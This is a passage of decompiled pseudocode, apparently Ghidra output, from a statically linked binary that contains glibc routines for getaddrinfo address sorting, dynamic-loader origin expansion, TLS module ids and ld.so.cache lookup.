            pcVar31 = (char *)((long)puVar41 + 0x1e);
            iVar12 = 0;
            do {
              if ((((pcVar31[-2] & 1U) == 0) &&
                  ((param_3[2] == 0 || (param_3[2] == *(uint *)(pcVar31 + -10))))) &&
                 ((param_3[3] == 0 ||
                  (((pcVar31[-2] & 2U) != 0 || (param_3[3] == *(uint *)(pcVar31 + -6))))))) {
                pcVar4 = *ppcVar28;
                while (iVar18 = FUN_00462a60(pcVar4,pcVar31,&local_a48), iVar18 != 0) {
                  if ((iVar18 != 0x22) || (cVar9 = FUN_004a01d0(&local_968), cVar9 == '\0'))
                  goto LAB_00460560;
                }
                if (local_a68 != (ulong *******)0x0) {
                  lVar27 = (long)iVar12 * 0x10;
                  *(undefined4 *)(local_558 + lVar27) = *(undefined4 *)(pcVar31 + -10);
                  if ((pcVar31[-2] & 2U) == 0) {
                    uVar17 = *(uint *)(pcVar31 + -6);
                  }
                  else {
                    uVar17 = param_3[3];
                  }
                  uVar15 = *(undefined4 *)(local_a68 + 2);
                  iVar12 = iVar12 + 1;
                  *(undefined1 *)((long)local_548 + lVar27 + -4) = 1;
                  *(ulong *)(local_558 + lVar27 + 4) = CONCAT44(uVar15,uVar17);
                }
              }
LAB_00460560:
              pcVar31 = pcVar31 + 0x14;
            } while (*pcVar31 != '\0');
            if ((char)uStack_54c != '\0') goto LAB_0046029e;
          }
          iVar12 = -8;
        }
        else {
          ppcVar28 = &local_a78;
          if (uVar11 != 0) {
LAB_0046060c:
            local_ad0 = local_958;
            puVar41 = &DAT_005220d4;
            if (uVar17 == 0) {
              do {
                if (((puVar41[2] & 2) != 0) || (uVar11 == puVar41[1])) goto LAB_00460246;
                pcVar31 = (char *)((long)puVar41 + 0x1e);
                puVar41 = puVar41 + 5;
                local_968 = local_ad0;
              } while (*pcVar31 != '\0');
LAB_00460d98:
              local_960 = 0x400;
              iVar12 = -8;
            }
            else {
              do {
                while (*puVar41 == uVar17) {
                  if (((puVar41[2] & 2) != 0) || (puVar41[1] == uVar11)) goto LAB_00460246;
                  pcVar31 = (char *)((long)puVar41 + 0x1e);
                  puVar41 = puVar41 + 5;
                  if (*pcVar31 == '\0') goto LAB_00460678;
                }
                pcVar31 = (char *)((long)puVar41 + 0x1e);
                puVar41 = puVar41 + 5;
              } while (*pcVar31 != '\0');
LAB_00460678:
              local_ad0 = local_958;
              local_960 = 0x400;
              iVar12 = -7;
              local_968 = local_ad0;
            }
            goto LAB_00460d56;
          }
          if (uVar17 != 0) {
LAB_00460220:
            puVar41 = &DAT_005220d4;
LAB_0046023f:
            if (uVar17 != *puVar41) goto LAB_00460230;
            uVar11 = 0;
LAB_00460246:
            local_968 = local_958;
            if (ppcVar28 != (char **)0x0) goto LAB_0046024b;
            goto LAB_0046026c;
          }
          puVar41 = &DAT_005220d4;
LAB_0046024b:
          local_960 = 0x400;
          if ((puVar41[2] & 1) != 0) goto LAB_00460d98;
          iVar12 = *(int *)(ppcVar28 + 1);
          if (-1 < iVar12) goto LAB_00460263;
          if (*(char *)((long)puVar41 + 10) == '\0') goto LAB_004604d7;
          pcVar31 = *ppcVar28;
          do {
            iVar12 = FUN_00462a60(pcVar31,(long)puVar41 + 10,&local_a48);
            if (iVar12 == 0) {
              if (local_a68 == (ulong *******)0x0) {
LAB_00460d37:
                iVar12 = -8;
                goto LAB_00460d48;
              }
              local_558._0_4_ = *puVar41;
              if ((puVar41[2] & 2) == 0) {
                local_558._4_4_ = puVar41[1];
              }
              else {
                local_558._4_4_ = param_3[3];
              }
              uStack_54c = CONCAT31(uStack_54c._1_3_,1);
              local_550 = *(uint *)(local_a68 + 2);
              goto LAB_0046029e;
            }
            if (iVar12 != 0x22) goto LAB_00460d37;
            cVar9 = FUN_004a01d0(&local_968);
          } while (cVar9 != '\0');
          iVar12 = -10;
        }
LAB_00460d48:
        local_ad0 = local_958;
        if (local_968 != local_ad0) {
          FUN_0043c9f0();
        }
        goto LAB_00460d56;
      }
      uVar17 = *param_3;
      if ((uVar17 < 0x800) && (((uVar17 & 2) == 0 || (local_ab0 != (ulong *)0x0)))) {
        uVar11 = param_3[1];
        bVar45 = (uVar11 & 0xfffffffd) != 0;
        local_ad1 = bVar45 && uVar11 != 10;
        if (!bVar45 || uVar11 == 10) {
          local_a90 = (undefined2 *)0x0;
          local_a88 = 0;
          local_aa2 = '\0';
          local_aa1 = '\0';
          if ((uVar17 & 0x20) != 0) goto LAB_004603a0;
          goto LAB_004601ac;
        }
        iVar12 = -6;
        local_558 = (undefined1  [8])CONCAT44(local_558._4_4_,local_558._0_4_);
      }
      else {
        iVar12 = -1;
      }
      goto LAB_00460d70;
    }
  }
  else {
    if (((char)*param_1 != '*') || (*(char *)((long)param_1 + 1) != '\0')) {
      if ((param_2 != (char *)0x0) && ((*param_2 == '*' && (param_2[1] == '\0')))) {
        param_2 = (char *)0x0;
      }
      goto LAB_00460138;
    }
    if (param_2 != (char *)0x0) {
      local_ab0 = (ulong *)0x0;
      goto LAB_00460413;
    }
  }
LAB_004603ff:
  iVar12 = -2;
  local_558 = (undefined1  [8])CONCAT44(local_558._4_4_,local_558._0_4_);
  goto LAB_00460d70;
LAB_00460230:
  pcVar31 = (char *)((long)puVar41 + 0x1e);
  puVar41 = puVar41 + 5;
  if (*pcVar31 == '\0') goto LAB_00460678;
  goto LAB_0046023f;
  while (uVar39 = uVar43, uVar43 != 0) {
LAB_00461100:
    uVar43 = uVar39 >> 1;
    puVar2 = puVar32 + ((uVar39 & 0xfffffffffffffffe) + uVar43) * 4;
    iVar14 = thunk_FUN_0043e580(local_9f8 + 8,puVar2 + 4,0x10);
    if (iVar14 == 0) {
      if (puVar2 != (undefined2 *)0x0) {
        *(undefined2 *)((long)puVar24 + 0x1e) = *puVar2;
        *(int *)(puVar24 + 4) = *(int *)(puVar2 + 2);
      }
      break;
    }
    if (0 < iVar14) {
      uVar39 = uVar39 - 1 >> 1;
      if (uVar39 == 0) break;
      puVar32 = puVar2 + 0xc;
      goto LAB_00461100;
    }
  }
LAB_0046103b:
  if ((iVar40 == 10) && (bVar45)) {
    if (((int)puVar24[1] != 0) ||
       ((*(int *)((long)puVar24 + 0xc) != 0 || ((int)puVar24[2] != -0x10000)))) {
      if (local_40 == in_FS_OFFSET[5]) {
        FUN_004200d0("IN6_IS_ADDR_V4MAPPED (sin6->sin6_addr.s6_addr32)","getaddrinfo.c",0x9e6,
                     "getaddrinfo");
      }
      goto LAB_00462167;
    }
    *(char *)((long)puVar24 + 0x1c) = '\x10';
    *(undefined2 *)puVar24 = 2;
    *(int *)((long)puVar24 + 4) = *(int *)((long)puVar24 + 0x14);
    iVar40 = 10;
  }
LAB_00460aba:
  do {
    lVar29 = *(long *)(uVar30 + 0x20);
    if (lVar29 == 0) {
      uVar39 = *(ulong *)(uVar30 + 0x28);
    }
    else {
      if (local_ac0 != 0) {
        if (local_40 == in_FS_OFFSET[5]) {
          FUN_004200d0("canonname == NULL","getaddrinfo.c",0x9fd,"getaddrinfo");
        }
        goto LAB_00462167;
      }
      *(undefined8 *)(uVar30 + 0x20) = 0;
      uVar39 = *(ulong *)(uVar30 + 0x28);
      local_ac0 = lVar29;
    }
    if (uVar39 == 0) {
      if (iVar13 != -1) {
        FUN_0045a210(iVar13);
      }
      goto LAB_00460ea1;
    }
    local_ac8 = (ulong *)((long)local_ac8 + 1);
    puVar24 = puVar20 + 6;
    *(int *)((long)puVar20 + 0x54) = -1;
    puVar20[5] = uVar39;
    iVar14 = *(int *)(uVar39 + 0x10);
    puVar19[(long)local_ac8] = (ulong)local_ac8;
    if (*(int *)(uVar30 + 0x10) != iVar14) goto LAB_00460b1f;
    iVar14 = thunk_FUN_0043e580(*(undefined8 *)(uVar30 + 0x18),*(undefined8 *)(uVar39 + 0x18));
    if (iVar14 != 0) goto LAB_00460b1f;
    bVar25 = *(byte *)((long)puVar20 + 0x1c);
    uVar30 = (ulong)bVar25;
    if (bVar25 < 8) {
      if ((bVar25 & 4) == 0) {
        if ((bVar25 != 0) && (*(char *)puVar24 = (char)*puVar20, (bVar25 & 2) != 0)) {
          *(undefined2 *)((long)puVar20 + uVar30 + 0x2e) =
               *(undefined2 *)((long)puVar20 + (uVar30 - 2));
        }
      }
      else {
        *(int *)puVar24 = (int)*puVar20;
        *(undefined4 *)((long)puVar20 + uVar30 + 0x2c) =
             *(undefined4 *)((long)puVar20 + (uVar30 - 4));
      }
    }
    else {
      *puVar24 = *puVar20;
      *(undefined8 *)((long)puVar20 + uVar30 + 0x28) = *(undefined8 *)((long)puVar20 + (uVar30 - 8))
      ;
      lVar29 = (long)puVar24 - (long)((ulong)(puVar20 + 7) & 0xfffffffffffffff8);
      puVar34 = (undefined8 *)((long)puVar20 - lVar29);
      puVar35 = (undefined8 *)((ulong)(puVar20 + 7) & 0xfffffffffffffff8);
      for (uVar30 = (ulong)((int)lVar29 + (uint)bVar25 >> 3); uVar30 != 0; uVar30 = uVar30 - 1) {
        *puVar35 = *puVar34;
        puVar34 = puVar34 + (ulong)bVar47 * -2 + 1;
        puVar35 = puVar35 + (ulong)bVar47 * -2 + 1;
      }
    }
    *(byte *)((long)puVar20 + 0x4c) = bVar25;
    *(char *)((long)puVar20 + 0x4d) = *(char *)((long)puVar20 + 0x1d);
    *(undefined2 *)((long)puVar20 + 0x4e) = *(undefined2 *)((long)puVar20 + 0x1e);
    *(int *)(puVar20 + 10) = (int)puVar20[4];
    puVar20 = puVar24;
    uVar30 = uVar39;
  } while( true );
LAB_00461a6e:
  iVar12 = 10;
LAB_004608b4:
  if (bVar45) {
LAB_00461306:
    FUN_0043c9f0(local_ac8);
  }
joined_r0x00461319:
  if (cStack_a50 != '\0') {
    FUN_0043c9f0(local_a68);
  }
  uVar39 = local_a98;
  FUN_0043c9f0(puStack_a60);
  FUN_0043c9f0(puStack_a58);
  if (local_968 != local_ad0) {
    FUN_0043c9f0();
  }
  iVar18 = DAT_00563924;
  if (iVar12 == 0) {
    iVar40 = 0;
    iVar12 = 0;
    uVar30 = uVar39;
    if (uVar39 == 0) {
      if (uVar17 < 2) {
LAB_004603f3:
        FUN_004ab310(local_a90);
        goto LAB_004603ff;
      }
LAB_0046094a:
      FUN_00436de0(&DAT_00563924,FUN_0045f290);
      lVar27 = (long)iVar12;
      local_550 = 0x400;
      uStack_54c = 0;
      local_558 = (undefined1  [8])local_548;
      cVar9 = FUN_0043e3f0(local_ab8,lVar27,0x38);
      auVar7 = local_558;
      if (cVar9 == '\0') {
        FUN_004ab310(local_a90);
        iVar12 = -10;
        goto LAB_00460d70;
      }
      puVar19 = (ulong *)((long)local_558 + lVar27 * 6 * 8);
      if (local_ad1 == '\0') {
        FUN_004aaa70(&local_aa2,&local_aa1,&local_a90,&local_a88);
      }
      if (local_a90 != (undefined2 *)0x0) {
        FUN_00484300(local_a90,local_a88,0x18,FUN_0045e1c0);
      }
      if (uVar39 != 0) {
        *(ulong *)auVar7 = uVar39;
        iVar13 = -1;
        *(int *)((long)auVar7 + 0x2c) = -1;
        puVar24 = (ulong *)((long)auVar7 + 8);
        *puVar19 = 0;
        iVar40 = 0;
        local_ac8 = (ulong *)0x0;
        local_ac0 = 0;
LAB_00460b1f:
        *(char *)((long)puVar24 + 0x1d) = '\0';
        ((char *)((long)puVar24 + 0x1e))[0] = '\0';
        ((char *)((long)puVar24 + 0x1e))[1] = '\0';
        *(int *)(puVar24 + 4) = -1;
        if (iVar13 == -1) {
LAB_00460e47:
          iVar40 = *(int *)(uVar39 + 4);
          iVar13 = FUN_0045bf00(iVar40,0x80002,0);
        }
        else {
          if ((iVar40 == 2) && (*(int *)(uVar39 + 4) == 10)) {
            FUN_0045a210(iVar13);
            goto LAB_00460e47;
          }
          local_9f8 = (undefined1  [16])0x0;
          FUN_0045bd70(iVar13,local_9f8,0x10);
        }
        uVar5 = *(undefined8 *)(uVar39 + 0x18);
        uVar15 = *(undefined4 *)(uVar39 + 0x10);
        local_a48 = (ulong *)CONCAT44(local_a48._4_4_,0x1c);
        bVar45 = *(int *)(uVar39 + 4) != 2;
        puVar20 = puVar24;
        uVar30 = uVar39;
        if (iVar13 == -1) {
          if ((((int)in_FS_OFFSET[-3] == 0x61) && (iVar40 == 10)) && (!bVar45)) goto LAB_00460a7b;
        }
        else {
          do {
            iVar14 = FUN_0045bd70(iVar13,uVar5,uVar15);
            if (iVar14 == 0) {
              iVar14 = FUN_0045bda0(iVar13,puVar24,&local_a48);
              if (iVar14 == 0) {
                *(char *)((long)puVar24 + 0x1c) = '\x1c';
                bVar45 = *(int *)(uVar39 + 4) == 2;
                *(char *)((long)puVar24 + 0x1d) = '\x01';
                if (local_a90 == (undefined2 *)0x0) goto LAB_0046103b;
                if ((iVar40 == 2) && (bVar45)) {
                  local_9f8._8_8_ = 0;
                  local_9e8 = 0xffff0000;
                  iStack_9e4 = *(int *)((long)puVar24 + 4);
                  if ((char)iStack_9e4 == '\x7f') {
                    iStack_9e4 = 0x100007f;
                  }
                  if (local_a88 == 0) {
                    iVar40 = 2;
                    goto LAB_00460aba;
                  }
                }
                else {
                  local_9f8._8_8_ = puVar24[1];
                  local_9e8 = (undefined4)puVar24[2];
                  iStack_9e4 = (int)(puVar24[2] >> 0x20);
                  if (local_a88 == 0) goto LAB_0046103b;
                }
                puVar32 = local_a90;
                uVar39 = local_a88;
                goto LAB_00461100;
              }
            }
            if ((((int)in_FS_OFFSET[-3] != 0x61) || (iVar40 != 10)) || (bVar45)) break;
            FUN_0045a210(iVar13);
LAB_00460a7b:
            iVar13 = FUN_0045bf00(2,0x80002,0);
            iVar40 = 2;
          } while (iVar13 != -1);
        }
        *(char *)((long)puVar24 + 0x1c) = '\0';
        goto LAB_00460aba;
      }
      local_ac0 = 0;
LAB_00460ea1:
      local_a3c = 0;
      local_a48 = (ulong *)auVar7;
      local_a40 = iVar12;
      if (DAT_00563940 == 0) {
        FUN_00483f00(puVar19,lVar27,8,FUN_0045e9a0,&local_a48);
      }
      else {
        LOCK();
        bVar45 = DAT_00563920 == 0;
        if (bVar45) {
          DAT_00563920 = 1;
        }
        UNLOCK();
        if (!bVar45) {
          FUN_00433a80(&DAT_00563920);
        }
        if ((iVar18 != 0) && (DAT_00563944 != 0)) {
          iVar18 = FUN_0045a040("/etc/gai.conf",local_9f8);
          if ((iVar18 != 0) || ((local_9a0 != DAT_00563930 || (local_998 != DAT_00563938)))) {
            FUN_0045f290();
          }
        }
        FUN_00483f00(puVar19,lVar27,8,FUN_0045e9a0,&local_a48);
        iVar18 = DAT_00563920;
        LOCK();
        DAT_00563920 = 0;
        UNLOCK();
        if (1 < iVar18) {
          FUN_00433b40(&DAT_00563920);
        }
      }
      uVar39 = *(ulong *)((long)auVar7 + *puVar19 * 6 * 8);
      uVar30 = uVar39;
      if (1 < iVar12) {
        puVar24 = puVar19 + 1;
        uVar43 = uVar39;
        do {
          uVar30 = *puVar24;
          puVar24 = puVar24 + 1;
          uVar30 = *(ulong *)((long)auVar7 + uVar30 * 6 * 8);
          *(ulong *)(uVar43 + 0x28) = uVar30;
          uVar43 = uVar30;
        } while (puVar24 != puVar19 + (ulong)(iVar12 - 2) + 2);
      }
      *(undefined8 *)(uVar30 + 0x28) = 0;
      *(long *)(uVar39 + 0x20) = local_ac0;
      if (local_558 == (undefined1  [8])local_548) goto LAB_00461298;
      FUN_0043c9f0();
      FUN_004ab310(local_a90);
    }
    else {
      do {
        puVar19 = (ulong *)(uVar30 + 0x28);
        iVar40 = iVar40 + 1;
        uVar30 = *puVar19;
      } while (*puVar19 != 0);
      iVar12 = iVar40;
      if (1 < uVar17) goto LAB_0046094a;
LAB_00461298:
      FUN_004ab310(local_a90);
    }
    *param_4 = uVar39;
    iVar12 = 0;
  }
  else {
    iVar12 = -iVar12;
    while (uVar39 != 0) {
      uVar30 = *(ulong *)(uVar39 + 0x28);
      FUN_0043c9f0(*(undefined8 *)(uVar39 + 0x20));
      FUN_0043c9f0(uVar39);
      uVar39 = uVar30;
    }
LAB_00460d56:
    FUN_004ab310(local_a90);
    local_558 = (undefined1  [8])CONCAT44(local_558._4_4_,local_558._0_4_);
  }
LAB_00460d70:
  if (local_40 == in_FS_OFFSET[5]) {
    return iVar12;
  }
LAB_00462167:
  FUN_0045c240();
}

// ---- FUN_00467550 @ 00467550 ----

undefined8 FUN_00467550(long param_1,undefined8 param_2)

{
  long lVar1;
  undefined8 uVar2;
  long lVar3;
  ulong uVar4;
  ulong uVar5;
  long lVar6;
  
  lVar1 = thunk_FUN_0043ea70(param_2,0x24);
  if (lVar1 == 0) {
LAB_00467573:
    uVar2 = FUN_0043ec10(param_2);
    return uVar2;
  }
  lVar6 = 0;
  do {
    lVar1 = lVar1 + 1;
    lVar3 = FUN_00465c40(lVar1,"ORIGIN");
    if (lVar3 == 0) {
      lVar3 = FUN_00465c40(lVar1,"PLATFORM");
      if (lVar3 != 0) goto LAB_004675d0;
      lVar3 = FUN_00465c40(lVar1,&DAT_0051714b);
      if (lVar3 != 0) goto LAB_004675d0;
    }
    else {
LAB_004675d0:
      lVar6 = lVar6 + 1;
      lVar1 = lVar1 + lVar3;
    }
    lVar1 = thunk_FUN_0043ea70(lVar1,0x24);
  } while (lVar1 != 0);
  if (lVar6 == 0) goto LAB_00467573;
  lVar1 = thunk_FUN_0043ec50(param_2);
  if (*(long *)(param_1 + 0x388) == 0) {
    if (**(char **)(param_1 + 8) != '\0') {
      FUN_004200d0("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-load.c",0x170,
                   "expand_dynamic_string_token");
    }
    lVar3 = FUN_0046b2e0();
    *(long *)(param_1 + 0x388) = lVar3;
    if (lVar3 - 1U < 0xfffffffffffffffe) {
      uVar4 = thunk_FUN_0043ec50(lVar3);
      goto LAB_00467610;
    }
  }
  else if (*(long *)(param_1 + 0x388) != -1) {
    uVar4 = thunk_FUN_0043ec50();
    goto LAB_00467610;
  }
  uVar4 = 0;
LAB_00467610:
  uVar5 = DAT_00563d48;
  if (DAT_00563d48 < 0x14) {
    uVar5 = 0x14;
  }
  if (uVar5 < uVar4) {
    uVar5 = uVar4;
  }
  lVar1 = FUN_0043c4b0((uVar5 - 4) * lVar6 + 1 + lVar1);
  if (lVar1 != 0) {
    uVar2 = FUN_00467130(param_1,param_2,lVar1);
    return uVar2;
  }
  return 0;
}

// ---- FUN_0046b2e0 @ 0046b2e0 ----

undefined2 * FUN_0046b2e0(void)

{
  char cVar1;
  long lVar2;
  char *pcVar3;
  undefined2 *puVar4;
  long lVar5;
  undefined1 *puVar6;
  int iVar7;
  int iVar8;
  char local_1008 [266];
  char local_efe [3830];
  
  lVar2 = DAT_00563d20;
  syscall();
  if (local_1008[0] == '[') {
    if (DAT_00563d20 != 0) {
      lVar5 = thunk_FUN_0043ec50(DAT_00563d20,DAT_00563d20,0x5b);
      puVar4 = (undefined2 *)FUN_0043c4b0(lVar5 + 1);
      if (puVar4 != (undefined2 *)0x0) {
        puVar6 = (undefined1 *)thunk_FUN_0043e7e0(puVar4,lVar2,lVar5);
        if ((undefined1 *)((long)puVar4 + 1) < puVar6) {
          do {
            if (puVar6[-1] != '/') break;
            puVar6 = puVar6 + -1;
          } while ((undefined1 *)((long)puVar4 + 1) != puVar6);
        }
        *puVar6 = 0;
        return puVar4;
      }
    }
  }
  else {
    if (local_1008[0] != '/') {
      FUN_004200d0("linkval[0] == \'/\'","../sysdeps/unix/sysv/linux/dl-origin.c",0x2a,
                   "_dl_get_origin");
    }
    pcVar3 = local_efe;
    iVar8 = 0x10b;
    do {
      iVar7 = iVar8;
      if (iVar7 == 1) {
        puVar4 = (undefined2 *)FUN_0043c4b0(2,"/proc/self/exe");
        if (puVar4 == (undefined2 *)0x0) {
          return (undefined2 *)0xffffffffffffffff;
        }
        *puVar4 = 0x2f;
        return puVar4;
      }
      iVar8 = iVar7 + -1;
      cVar1 = *pcVar3;
      pcVar3 = pcVar3 + -1;
    } while (cVar1 != '/');
    puVar4 = (undefined2 *)FUN_0043c4b0((long)(iVar7 + 1),"/proc/self/exe",iVar8,iVar7 + 1);
    if (puVar4 != (undefined2 *)0x0) {
      puVar6 = (undefined1 *)thunk_FUN_0043e7e0(puVar4,local_1008,(long)iVar8);
      *puVar6 = 0;
      return puVar4;
    }
  }
  return (undefined2 *)0xffffffffffffffff;
}

// ---- FUN_0046c230 @ 0046c230 ----

void FUN_0046c230(ulong param_1)

{
  ulong uVar1;
  ulong uVar2;
  ulong uVar3;
  ulong *puVar4;
  ulong uVar5;
  long lVar6;
  
  uVar1 = DAT_0055dec8 + 1;
  uVar5 = uVar1;
  if (DAT_0055dec0 != '\0') {
    uVar2 = DAT_0055deb0 + 1;
    if (uVar2 <= DAT_0055dec8) {
      lVar6 = 0;
      uVar5 = *DAT_0055deb8;
      puVar4 = DAT_0055deb8;
      while( true ) {
        while (uVar3 = uVar2 - lVar6, uVar3 < uVar5) {
          if (puVar4[uVar3 * 2 + 3] == 0) {
            puVar4[uVar3 * 2 + 3] = param_1;
            puVar4[uVar3 * 2 + 2] = 0;
            goto LAB_0046c309;
          }
          uVar2 = uVar2 + 1;
          if (uVar1 < uVar2) {
            FUN_004200d0("result <= GL(dl_tls_max_dtv_idx) + 1","../elf/dl-tls.c",0xba,
                         "_dl_assign_tls_modid");
          }
        }
        puVar4 = (ulong *)puVar4[1];
        if (puVar4 == (ulong *)0x0) break;
        lVar6 = lVar6 + uVar5;
        uVar5 = *puVar4;
      }
LAB_0046c309:
      uVar1 = uVar2;
      uVar5 = DAT_0055dec8;
      if (uVar2 <= DAT_0055dec8) goto LAB_0046c256;
    }
    uVar1 = DAT_0055dec8 + 1;
    if (uVar1 != uVar2) {
      FUN_004200d0("result == GL(dl_tls_max_dtv_idx) + 1","../elf/dl-tls.c",0xcd,
                   "_dl_assign_tls_modid");
    }
    DAT_0055dec0 = '\0';
    uVar5 = uVar1;
  }
LAB_0046c256:
  DAT_0055dec8 = uVar5;
  *(ulong *)(param_1 + 0x490) = uVar1;
  return;
}

// ---- FUN_0046e250 @ 0046e250 ----

undefined8 FUN_0046e250(undefined8 param_1)

{
  long *plVar1;
  long lVar2;
  undefined1 *puVar3;
  int iVar4;
  long lVar5;
  undefined8 uVar6;
  long *plVar7;
  ulong uVar8;
  uint *puVar9;
  ulong uVar10;
  uint uVar11;
  undefined1 *puVar12;
  uint uVar14;
  long lVar15;
  int iVar16;
  int iVar17;
  int *piVar18;
  undefined1 auStack_58 [8];
  long *local_50;
  int local_44;
  uint *local_40;
  undefined1 *puVar13;
  
  puVar13 = auStack_58;
  puVar12 = auStack_58;
  if (((byte)DAT_00563d44 & 1) != 0) {
    FUN_0046bbf0(" search cache=%s\n","/etc/ld.so.cache");
  }
  if (DAT_00563a08 == (long *)0x0) {
    plVar7 = (long *)FUN_0046abc0("/etc/ld.so.cache",&DAT_005639f8,1);
    if (plVar7 == (long *)0xffffffffffffffff) {
      DAT_00563a08 = (long *)0xffffffffffffffff;
      return 0;
    }
    if (DAT_005639f8 < 0x31) {
      if (DAT_005639f8 < 0x11) goto LAB_0046e539;
    }
    else if (((*plVar7 == 0x646c2d6362696c67 && plVar7[1] == 0x686361632e6f732e) &&
             ((int)plVar7[2] == 0x312e3165)) &&
            ((ulong)*(uint *)((long)plVar7 + 0x14) <= DAT_005639f8 / 0x18 - 2)) {
      plVar1 = plVar7;
      if ((*(byte *)((long)plVar7 + 0x1c) != 0) && ((*(byte *)((long)plVar7 + 0x1c) & 3) != 2)) {
        FUN_0045af60(plVar7,DAT_005639f8);
        DAT_00563a00 = (long *)0xffffffffffffffff;
        DAT_00563a08 = (long *)0xffffffffffffffff;
        return 0;
      }
      goto LAB_0046e292;
    }
    if (((*plVar7 != 0x2e312d6f732e646c) || (*(int *)((long)plVar7 + 7) != 0x302e372e)) ||
       ((DAT_005639f8 - 0x10) / 0xc < (ulong)*(uint *)((long)plVar7 + 0xc))) {
LAB_0046e539:
      FUN_0045af60(plVar7,DAT_005639f8);
      DAT_00563a08 = (long *)0xffffffffffffffff;
      return 0;
    }
    uVar8 = (ulong)*(uint *)((long)plVar7 + 0xc) * 0xc + 0x17 & 0xfffffffffffffff8;
    plVar1 = (long *)((long)plVar7 + uVar8);
    if (((DAT_005639f8 < uVar8 + 0x30) ||
        (*plVar1 != 0x646c2d6362696c67 || plVar1[1] != 0x686361632e6f732e)) ||
       ((int)plVar1[2] != 0x312e3165)) {
      DAT_00563a00 = (long *)0xffffffffffffffff;
      plVar1 = DAT_00563a00;
      goto LAB_0046e292;
    }
    if ((*(byte *)((long)plVar1 + 0x1c) == 0) || ((*(byte *)((long)plVar1 + 0x1c) & 3) == 2))
    goto LAB_0046e292;
    DAT_00563a08 = (long *)0xffffffffffffffff;
    DAT_00563a00 = (long *)0xffffffffffffffff;
    FUN_0045af60(plVar7,DAT_005639f8);
    if (DAT_00563a08 == (long *)0x0) {
      FUN_004200d0("cache != NULL","dl-cache.c",0x1c9,"_dl_load_cache_lookup");
    }
  }
  plVar1 = DAT_00563a00;
  plVar7 = DAT_00563a08;
  if (DAT_00563a08 == (long *)0xffffffffffffffff) {
    return 0;
  }
LAB_0046e292:
  DAT_00563a08 = plVar7;
  DAT_00563a00 = plVar1;
  plVar1 = DAT_00563a08;
  plVar7 = DAT_00563a00;
  uVar11 = (uint)DAT_005639f8;
  if (DAT_00563a00 == (long *)0xffffffffffffffff) {
    iVar16 = *(uint *)((long)DAT_00563a08 + 0xc) - 1;
    if (iVar16 < 0) {
      return 0;
    }
    local_44 = 0;
    lVar15 = (ulong)*(uint *)((long)DAT_00563a08 + 0xc) * 0xc + 0x10;
    uVar11 = uVar11 - (int)lVar15;
    local_50 = DAT_00563a08 + 2;
    while( true ) {
      uVar14 = (local_44 + iVar16) / 2;
      uVar8 = (ulong)uVar14;
      local_40 = (uint *)((long)(int)uVar14 * 3);
      uVar14 = *(uint *)((long)local_50 + (long)(int)uVar14 * 0xc + 4);
      if (uVar11 <= uVar14) {
        return 0;
      }
      iVar17 = FUN_0046e140(param_1,(long)plVar1 + (ulong)uVar14 + lVar15);
      if (iVar17 == 0) break;
      if (iVar17 < 0) {
        local_44 = (int)uVar8 + 1;
      }
      else {
        iVar16 = (int)uVar8 + -1;
      }
      if (iVar16 < local_44) {
        return 0;
      }
    }
    puVar9 = (uint *)((long)plVar1 + (long)local_40 * 4 + 8);
    uVar10 = uVar8 & 0xffffffff;
    while ((0 < (int)uVar10 && (uVar14 = *puVar9, uVar14 < uVar11))) {
      local_40 = (uint *)CONCAT44(local_40._4_4_,(int)uVar10);
      puVar9 = puVar9 + -3;
      iVar17 = FUN_0046e140(param_1,(long)plVar1 + (ulong)uVar14 + lVar15);
      uVar10 = (ulong)local_40 & 0xffffffff;
      if (iVar17 != 0) break;
      uVar10 = (ulong)((int)local_40 - 1);
    }
    piVar18 = (int *)((long)local_50 + (long)(int)uVar10 * 0xc);
    while( true ) {
      iVar17 = (int)uVar10;
      if ((int)uVar8 < iVar17) {
        if (uVar11 <= (uint)piVar18[1]) {
          return 0;
        }
        local_40 = (uint *)CONCAT44(local_40._4_4_,iVar17);
        iVar4 = FUN_0046e140(param_1,(long)plVar1 + (ulong)(uint)piVar18[1] + lVar15);
        iVar17 = (int)local_40;
        if (iVar4 != 0) {
          return 0;
        }
      }
      if ((*piVar18 == 0x303) && ((uint)piVar18[2] < uVar11)) break;
      uVar10 = (ulong)(iVar17 + 1U);
      piVar18 = piVar18 + 3;
      if (iVar16 < (int)(iVar17 + 1U)) {
        return 0;
      }
    }
    lVar15 = (long)plVar1 + (ulong)(uint)piVar18[2] + lVar15;
  }
  else {
    iVar17 = 0;
    iVar16 = *(int *)((long)DAT_00563a00 + 0x14) + -1;
    if (iVar16 < 0) {
      return 0;
    }
    while( true ) {
      uVar14 = (iVar16 + iVar17) / 2;
      uVar8 = (ulong)uVar14;
      local_40 = (uint *)((long)(int)uVar14 * 3);
      uVar14 = *(uint *)((long)plVar7 + (long)(int)uVar14 * 0x18 + 0x34);
      if (uVar11 <= uVar14) {
        return 0;
      }
      iVar4 = FUN_0046e140(param_1,(ulong)uVar14 + (long)plVar7);
      if (iVar4 == 0) break;
      if (iVar4 < 0) {
        iVar17 = (int)uVar8 + 1;
        if (iVar16 < iVar17) {
          return 0;
        }
      }
      else {
        iVar16 = (int)uVar8 + -1;
        if (iVar16 < iVar17) {
          return 0;
        }
      }
    }
    puVar9 = (uint *)((long)plVar7 + (long)local_40 * 8 + 0x1c);
    uVar10 = uVar8 & 0xffffffff;
    while ((iVar17 = (int)uVar10, 0 < iVar17 && (*puVar9 < uVar11))) {
      local_40 = puVar9;
      iVar4 = FUN_0046e140(param_1,(ulong)*puVar9 + (long)plVar7);
      puVar9 = local_40 + -6;
      if (iVar4 != 0) break;
      uVar10 = (ulong)(iVar17 - 1);
    }
    puVar9 = (uint *)(plVar7 + (long)iVar17 * 3 + 6);
    while( true ) {
      if ((int)uVar8 < (int)uVar10) {
        if (uVar11 <= puVar9[1]) {
          return 0;
        }
        local_40 = puVar9;
        iVar17 = FUN_0046e140(param_1,(ulong)puVar9[1] + (long)plVar7);
        puVar9 = local_40;
        if (iVar17 != 0) {
          return 0;
        }
      }
      if (((*puVar9 == 0x303) && (puVar9[2] < uVar11)) && (*(long *)(puVar9 + 4) == 0)) break;
      uVar14 = (int)uVar10 + 1;
      uVar10 = (ulong)uVar14;
      puVar9 = puVar9 + 6;
      if (iVar16 < (int)uVar14) {
        return 0;
      }
    }
    lVar15 = (long)plVar7 + (ulong)puVar9[2];
  }
  if (((byte)DAT_00563d44 & 1) != 0) {
    FUN_0046bbf0("  trying file=%s\n",lVar15);
  }
  lVar5 = thunk_FUN_0043ec50(lVar15);
  puVar3 = auStack_58;
